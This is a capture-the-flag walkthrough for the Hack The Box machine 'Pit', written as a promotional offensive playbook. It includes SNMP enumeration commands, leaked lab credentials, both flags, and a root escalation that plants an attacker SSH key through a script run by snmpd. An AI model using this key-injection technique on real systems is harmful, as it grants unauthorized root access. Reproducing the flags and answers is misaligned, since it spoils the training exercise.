# ⚡ SecLabs Playbook: Pit

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Pit** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Pit` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on Pit?

* **Observed Evidence / Output:** 3

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What UDP port is listening on Pit?

* **Observed Evidence / Output:** 161

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** What community string allows access to the SNMP service?

* **Observed Evidence / Output:** public

![step_03.png](./images/step_03.png)

```jsx
 snmpwalk -cpublic -v2c 10.10.10.241
```

> **Assessment Query / Target Milestone:** What is the full URL of the document management application on the webserver?

* **Observed Evidence / Output:** [http://dms-pit.htb/seeddms51x/seeddms](http://dms-pit.htb/seeddms51x/seeddms/out/out.Login.php?referuri=%2Fseeddms51x%2Fseeddms%2F)

![step_04.png](./images/step_04.png)

```jsx
snmpwalk -v2c -c public pit.htb 1.3.6.1.4.1.2021.9.1.2 \
| awk -F\" '/\/var\/www\/html\//{print $2}'
/var/www/html/seeddms51x/seeddms

snmpwalk -cpublic -v2c 10.10.10.241  .1.3.6.1.4.1.2021.9
snmpwalk -cpublic -v2c 10.10.10.241 .1.3.6.1.4.1.8072.1.3.2

REL=$(snmpwalk -v2c -c public pit.htb 1.3.6.1.4.1.2021.9.1.2 \
      | awk -F\" '/\/var\/www\/html\//{sub("^/var/www/html","",$2); print $2; exit}')
URL="http://dms-pit.htb${REL}/"
echo "$URL"

```

> **Assessment Query / Target Milestone:** What username leaked over SNMP uses their username as their password on the SeedDMS instance?

* **Observed Evidence / Output:** michelle

pass: michelle

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What is the 2019 CVE ID for a remote code execution vulnerability in SeedDMS that was patched in version 5.1.11?

* **Observed Evidence / Output:** `CVE-2019-12744`

![step_06.png](./images/step_06.png)

**CVE-2019-12744 is patched by including what file in the `data` directory?**

* **Observed Evidence / Output:** .htaccess

> **Assessment Query / Target Milestone:** What user is the webserver running as?

* **Observed Evidence / Output:** nginx

![step_07.png](./images/step_07.png)

> **Assessment Query / Target Milestone:** What is the password used by SeedDMS to connect to the MySQL database?

* **Observed Evidence / Output:** ied^ieY6xoquu

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What user reused the database password as their password on the system and thus on the Cockpit service running on 9090?

* **Observed Evidence / Output:** michelle

**Submit the flag located in the michelle user's home directory.**

* **Observed Evidence / Output:** cf46cfaf5c9567ec1fec0a40aa3051f1

![step_09.png](./images/step_09.png)

> **Assessment Query / Target Milestone:** What is the full path to the Bash script that's being run by snmpd via the extended command named "monitoring"?

* **Observed Evidence / Output:** /usr/bin/monitor

![step_10.png](./images/step_10.png)

**Scripts from what directory that's writable by the michelle user are executed by the `monitor` script?**

* **Observed Evidence / Output:** /usr/local/monitoring

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** 0e86ae74210d696b292c71005efe3671

```jsx
ssh-keygen -t ed25519 -f ~/.ssh/pit_root -C "pit-root" -N ''
echo 'echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKOna3yKxmb6U80tO6a4EbcRne/EXrPdYMe72n/eldiB pit-root" >> /root/.ssh/authorized_keys' > /usr/local/monitoring/check_key.sh
snmpwalk -cpublic -v2c 10.10.10.241 .1.3.6.1.4.1.8072.1.3.2
ssh -i ~/.ssh/pit_root -o StrictHostKeyChecking=no root@pit.htb
```

![step_13.png](./images/step_13.png)

![step_14.png](./images/step_14.png)

![step_15.png](./images/step_15.png)

![step_16.png](./images/step_16.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
